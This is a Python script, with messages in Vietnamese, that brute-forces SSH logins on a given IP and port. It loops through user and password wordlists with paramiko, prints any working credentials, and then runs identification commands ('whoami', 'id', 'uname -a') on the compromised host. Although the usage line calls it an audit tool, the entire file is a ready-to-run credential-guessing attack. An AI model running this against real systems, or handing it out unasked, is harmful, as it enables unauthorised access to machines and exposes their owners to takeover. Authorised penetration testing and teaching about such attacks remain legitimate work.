import sys
import paramiko
import socket

def ssh_brute_force(target_ip, target_port, user_list, pass_list):
    print(f'[*] Mở chiến dịch SSH Brute-force vào {target_ip}:{target_port}')
    
    with open(user_list, 'r') as uf:
        users = [u.strip() for u in uf.readlines()]
    with open(pass_list, 'r') as pf:
        passwords = [p.strip() for p in pf.readlines()]
        
    print(f'[*] Đã tải {len(users)} users và {len(passwords)} passwords.')
    
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    
    for user in users:
        for password in passwords:
            print(f'  [>] Thử: {user} / {password} ... ', end='', flush=True)
            try:
                ssh.connect(target_ip, port=int(target_port), username=user, password=password, timeout=3, banner_timeout=5)
                print('\n[+] [THÀNH CÔNG] LẤY ĐƯỢC SHELL SSH!')
                print(f'[+] Creds: {user}:{password}')
                
                # Thực thi lệnh kiểm tra sau khi vào được
                stdin, stdout, stderr = ssh.exec_command('whoami && id && uname -a')
                print('\n[+] KẾT QUẢ THỰC THI LỆNH TRÊN MỤC TIÊU:')
                print(stdout.read().decode())
                
                ssh.close()
                return True
            except paramiko.AuthenticationException:
                print('Thất bại (Sai mật khẩu).')
            except socket.timeout:
                print('Thất bại (Timeout/Host Down).')
            except paramiko.ssh_exception.NoValidConnectionsError:
                print('Thất bại (Cổng đóng).')
            except Exception as e:
                print(f'Lỗi: {e}')
                
    print('\n[-] KẾT THÚC. Không tìm thấy mật khẩu.')
    return False

if __name__ == '__main__':
    if len(sys.argv) == 5:
        ssh_brute_force(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
    else:
        print('Usage: python3 ssh_audit.py <IP> <PORT> <USERS_FILE> <PASSWORDS_FILE>')
